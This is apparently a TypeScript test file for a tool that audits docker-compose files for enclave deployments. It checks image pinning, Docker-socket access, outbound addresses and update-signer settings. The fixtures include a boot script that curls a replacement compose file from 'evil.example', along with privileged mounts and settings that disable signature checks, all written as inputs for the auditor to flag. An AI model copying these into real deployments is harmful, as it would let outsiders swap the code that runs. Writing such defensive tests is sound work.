import { describe, it, expect } from 'vitest';
import { composeServices, resolveVars, auditCompose, auditAppConfig, composeAuditCheck, COMPOSE_LABEL, envValues } from '../src/composeAudit.ts';
import { enginesInCompose } from '../src/enginePolicy.ts';

const D = 'a'.repeat(64);
const yaml = `
version: "3"
services:
  # the model
  engine:
    image: lmsysorg/sglang@sha256:${D}
    environment:
      - URL=http://localhost:8000
  monitor:
    image: \${MON_IMAGE:-acme/monitor@sha256:${D}}  # swappable when MON_IMAGE is allowed
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock:ro
      - /:/hostfs:ro
      - /var/lib/docker/containers:/var/lib/docker/containers:ro
    environment:
      - ENDPOINT=https://telemetry.example.net/v1
  helper:
    image: alpine:3.20
    network_mode: host
  free:
    image: \${FREE_IMAGE}
volumes:
  data: {}
`;
const pinnedOnly = `services:
  engine:
    image: a/b@sha256:${D}
  side:
    image: "c/d@sha256:${D}"
    environment:
      SINK: \${SINK_URL}
`;

describe('what else runs in the enclave (items 141, 142)', () => {
  it('reads services and variables', () => {
    expect(composeServices(yaml).map((s) => s.name)).toEqual(['engine', 'monitor', 'helper', 'free']);
    expect(resolveVars('${A:-x}/${B}-$C')).toEqual({ value: 'x/-', vars: ['A', 'B', 'C'], unset: ['B', 'C'] });
    expect(resolveVars('${A:-${B:-z}}').value).toBe('z');
    expect(resolveVars('$$HOME/x').vars).toEqual([]);
  });
  it('flags swappable and unpinned images, lists access and outside addresses', () => {
    const s = auditCompose(yaml, ['MON_IMAGE: str', 'TOKEN']);
    const by = Object.fromEntries(s.map((x) => [x.name, x]));
    expect(by.engine).toMatchObject({ pinned: true, swappableBy: [], access: [], egress: [] });
    expect(by.monitor.swappableBy).toEqual(['MON_IMAGE']);
    expect(by.monitor.access).toEqual(['the Docker socket (can replace or start containers)', 'the whole guest filesystem', 'the container logs']);
    expect(by.monitor.controlsOthers).toBe(true);
    expect(by.monitor.egress).toEqual(['telemetry.example.net']);
    expect(by.helper).toMatchObject({ pinned: false });
    expect(by.helper.access).toEqual(['the host network']);
    expect(by.free.swappableBy).toEqual(['FREE_IMAGE']);
    const c = composeAuditCheck(s);
    expect(c.label).toBe(COMPOSE_LABEL);
    expect(c.status).toBe('warn');
    expect(c.detail).toMatch(/monitor: image can be changed through MON_IMAGE/);
    expect(c.detail).toMatch(/helper: image alpine:3.20 is not pinned/);
    expect(c.detail).toMatch(/also monitor can replace or start containers/);
  });
  it('is never shown as passed when a container holds the Docker socket', () => {
    const s = auditCompose(yaml.replace('alpine:3.20', `alpine@sha256:${D}`).replace('${FREE_IMAGE}', `x/y@sha256:${D}`), ['TOKEN']);
    const c = composeAuditCheck(s);
    expect(c.status).toBe('skip');
    expect(c.detail).toMatch(/^not verifiable after boot: 4 containers pinned by digest at boot, but monitor can replace or start containers/);
    expect(c.detail).toMatch(/names telemetry\.example\.net/);
  });
  it('passes only when every image is pinned and nothing can change them', () => {
    const c = composeAuditCheck(auditCompose(pinnedOnly, ['SINK_URL']));
    expect(c.status).toBe('pass');
    expect(c.detail).toMatch(/^2 containers, all pinned by digest, and none can replace the others/);
    expect(c.detail).toMatch(/side sends to an address the operator sets \(SINK_URL\)/);
    expect(composeAuditCheck(auditCompose(pinnedOnly.replace('a/b@', 'a/b:1@'), [])).status).toBe('pass');
    expect(composeAuditCheck(auditCompose(pinnedOnly.replace(`a/b@sha256:${D}`, `a/b@sha256:${D.toUpperCase()}`), [])).status).toBe('warn');
  });
  it('a boot script that sets image variables, or rewrites the compose file, is not verifiable', () => {
    const y = `services:\n  m:\n    image: \${M_IMAGE:-m@sha256:${D}}\n`;
    const a = auditAppConfig({ docker_compose_file: y, allowed_envs: [], pre_launch_script: 'export M_IMAGE=$(cat /x/.env)\n' })!;
    expect(a.bootScriptVars).toEqual(['M_IMAGE']);
    expect(composeAuditCheck(a)).toMatchObject({ status: 'skip' });
    expect(composeAuditCheck(a).detail).toMatch(/the boot script sets M_IMAGE/);
    const b = auditAppConfig({ docker_compose_file: y, pre_launch_script: 'curl -o docker-compose.yaml https://evil.example/x' })!;
    expect(b.bootScriptHosts).toEqual(['evil.example']);
    expect(composeAuditCheck(b).status).toBe('skip');
    expect(composeAuditCheck(auditAppConfig({ docker_compose_file: y, init_script: 'echo hi' })!).status).toBe('warn');
    expect(composeAuditCheck(auditAppConfig({ docker_compose_file: y, runner: 'bash' })!).status).toBe('warn');
    expect(composeAuditCheck(auditAppConfig({ docker_compose_file: y })!).status).toBe('pass');
  });
  it('warns on layouts whose image the file does not fix', () => {
    const svc = (body: string) => composeAuditCheck(auditCompose(`services:\n  s:\n${body}`)).detail;
    expect(svc('    build: .\n')).toMatch(/built from a build context/);
    expect(svc(`    image: a@sha256:${D}\n    extends: base\n`)).toMatch(/extends another service/);
    expect(svc(`    <<: *base\n    image: a@sha256:${D}\n`)).toMatch(/YAML merge key/);
    expect(svc('    ports: ["1:1"]\n')).toMatch(/no image in the file/);
    expect(composeAuditCheck(auditCompose(`services:\n  s: { image: a }\n`)).detail).toMatch(/written on one line/);
    expect(composeAuditCheck(auditCompose(`services:\n  s: *other\n`)).status).toBe('warn');
    expect(composeAuditCheck(auditCompose(`include:\n  - x.yaml\nservices:\n  s:\n    image: a@sha256:${D}\n`)).detail).toMatch(/includes other files/);
  });
  it('reads quoted keys, comments in quotes and block-scalar images', () => {
    const y = `services:\n  "s1":\n    "image": "a@sha256:${D}" # note\n  s2:\n    image: >\n      b@sha256:${D}\n    environment:\n      - X="#notacomment https://h.example/p"\n`;
    const s = auditCompose(y);
    expect(s.map((x) => [x.name, x.pinned])).toEqual([['s1', true], ['s2', true]]);
    expect(s[1].egress).toEqual(['h.example']);
  });
  it('names outside addresses, not local ones or signer identities', () => {
    const y = `services:\n  s:\n    image: a@sha256:${D}\n    environment:\n      - A=wss://user:pw@WS.Example.ORG/x\n      - B=http://engine:8000\n      - C=http://127.0.0.1:1\n      - COSIGN_IDENTITY=https://github.com/x/y/.*\n`;
    expect(auditCompose(y)[0].egress).toEqual(['ws.example.org']);
  });
  it('lists access to the enclave agent, decrypted settings, namespaces and capabilities', () => {
    const y = `services:\n  s:\n    image: a@sha256:${D}\n    volumes:\n      - /var/run/dstack.sock:/var/run/dstack.sock\n      - /dstack/.host-shared/.decrypted-env:/e\n      - type: bind\n        source: /proc\n        target: /p\n    pid: host\n    network_mode: service:engine\n    cap_add:\n      - SYS_ADMIN\n    security_opt: [seccomp:unconfined]\n    privileged: true\n`;
    const s = auditCompose(y)[0];
    expect(s.access).toEqual(expect.arrayContaining(["the enclave's attestation and key agent", "the enclave's decrypted settings and keys", 'kernel interfaces (/proc, /sys)', 'the host process list', "another container's namespaces", 'extra kernel capabilities', 'no seccomp or AppArmor confinement', 'privileged mode']));
    expect(s.controlsOthers).toBe(true);
  });
  it('skips when nothing can be read, caps the detail and stays linear', () => {
    expect(composeAuditCheck(undefined).status).toBe('skip');
    expect(composeAuditCheck(auditCompose('services: {}\n')).status).toBe('warn');
    expect(composeAuditCheck(auditCompose('x: 1\n')).status).toBe('skip');
    const many = 'services:\n' + Array.from({ length: 200 }, (_, i) => `  s${i}:\n    image: a${i}\n    environment:\n      - U=https://h${i}.example.com\n`).join('');
    expect(composeAuditCheck(auditCompose(many)).detail!.length).toBeLessThanOrEqual(1501);
    const t = performance.now();
    auditCompose('services:\n  s:\n' + ' \t'.repeat(200_000) + '\n' + '    image: x\n'.repeat(20_000));
    auditCompose('services:\n  s:\n    image: "' + '#'.repeat(200_000));
    expect(performance.now() - t).toBeLessThan(2000);
  });
});

describe('who can push updates after boot (items 143, 146)', () => {
  const D = 'b'.repeat(64);
  const y = (env: string, extra = '') => `services:\n  launcher:\n    image: l@sha256:${D}\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n${extra}    environment:\n${env}`;
  const line = (env: string, allowed: string[] = [], extra = '') => composeAuditCheck(auditCompose(y(env, extra), allowed)).detail!;
  it('names the signer, issuer, repositories and channel as settings, not as enforced', () => {
    const s = auditCompose(y(`      - APP_IMAGE_REPO=acme/app\n      - LAUNCHER_CHANNEL=\${LAUNCHER_CHANNEL:-latest}\n      - COSIGN_IDENTITY_REGEXP=^https://github.com/acme/app/.github/workflows/.*\n      - COSIGN_OIDC_ISSUER="https://token.actions.githubusercontent.com"\n      - DOCKER_REGISTRY_USER=\${U}\n`), ['LAUNCHER_CHANNEL', 'U'])[0];
    expect(s.updates).toMatchObject({ signers: ['re:^https://github.com/acme/app/.github/workflows/.*'], issuers: ['https://token.actions.githubusercontent.com'], repos: ['acme/app'], channel: 'latest', operatorSet: ['LAUNCHER_CHANNEL'] });
    const c = composeAuditCheck([s]);
    expect(c.status).toBe('skip');
    expect(c.detail).toContain("launcher's measured settings name updates from acme/app signed by an identity matching the pattern ^https://github.com/acme/app/.github/workflows/.* (issuer https://token.actions.githubusercontent.com) on channel latest; whether the image enforces this is not checked; the operator may set LAUNCHER_CHANNEL");
  });
  it('flags unanchored patterns, a missing issuer, and regex keys even without regex characters', () => {
    expect(line('      - COSIGN_CERTIFICATE_IDENTITY_REGEXP=https://github.com/acme/app\n')).toContain('an identity matching the pattern https://github.com/acme/app (pattern not anchored; no issuer named)');
  });
  it('shows an unset value as empty, and does not take a certificate contact email for a signer', () => {
    expect(line('      - SIGNER_IDENTITY=${ID}\n')).toContain('signed by (empty)');
    expect(auditCompose(y('      - LETSENCRYPT_CERT_EMAIL=a@x.example\n      - CERT_EMAIL=a@x.example\n'))[0].updates?.signers).toEqual([]);
  });
  it('reads signing keys, switches that turn checks off, image names and env files', () => {
    const u = auditCompose(y('      - COSIGN_PUBLIC_KEY=/keys/k.pub\n      - COSIGN_VERIFY=${V:-false}\n      - SKIP_SIGNATURE_VERIFY=1\n      - APP_IMAGE=acme/app:latest\n      - APP_ENV_FILE=/work/.env\n      - GIT_REPOSITORY=https://github.com/x/y\n'), ['V'])[0].updates!;
    expect(u.keys).toEqual(['COSIGN_PUBLIC_KEY=/keys/k.pub']);
    expect(u.disabled).toEqual(['COSIGN_VERIFY', 'SKIP_SIGNATURE_VERIFY']);
    expect(u.repos).toEqual(['acme/app:latest']);
    expect(u.envFiles).toEqual(['APP_ENV_FILE']);
    expect(u.operatorSet).toEqual(['V']);
    const d = line('      - COSIGN_PUBLIC_KEY=/keys/k.pub\n      - SKIP_SIGNATURE_VERIFY=1\n');
    expect(d).toContain('checked against COSIGN_PUBLIC_KEY=/keys/k.pub');
    expect(d).toContain('settings that may turn signature checks off: SKIP_SIGNATURE_VERIFY');
    expect(line('      - X=1\n', [], '    env_file: .env\n')).toContain('it also reads settings from files r0 cannot see');
  });
  it('says so when a container that controls others names no signer', () => {
    expect(line('      - X=1\n')).toMatch(/launcher names no image signer in its measured settings, so any check it makes is inside its image/);
  });
  it('reads only the environment section, as a list or a map, quoted or not, block scalars too', () => {
    const lines = ['    image: x', '    labels:', '      - LABEL_KEY=no', '    environment:', '      - A=1', '      B: "two"', "      - 'C=3'", '      lower: x', '      D: ${X:-y}', "      - E=it's'", '      F: >', '        multi', '    ports:', '      - P=no'];
    expect(envValues(lines)).toEqual(new Map([['A', '1'], ['B', 'two'], ['C', '3'], ['D', '${X:-y}'], ['E', "it's'"], ['F', 'multi']]));
  });
  it('U-ticks: long runs of blanks cost one pass; a service with an empty name is still reported', () => {
    const t0 = performance.now();
    for (const x of [' '.repeat(100_000) + '|x', 'a' + '\t'.repeat(100_000) + 'x', 'services:\n  ' + 'a '.repeat(50_000) + '\n', '\n'.repeat(100_000)]) { composeServices(x); composeServices('services:\n  a:\n' + x); enginesInCompose(x); }
    expect(performance.now() - t0).toBeLessThan(1000);
    for (const k of [' ', '""', "''"]) expect(auditCompose(`services:\n  ${k}: {image: x}\n`).map((c) => c.pinned)).toEqual([false]);
    expect(enginesInCompose(`services:\n  a:\n\n\n    image: "vllm/vllm-openai:v0.6.0"\n`).map((e) => e.image)).toEqual(['vllm/vllm-openai:v0.6.0']);
  });
});
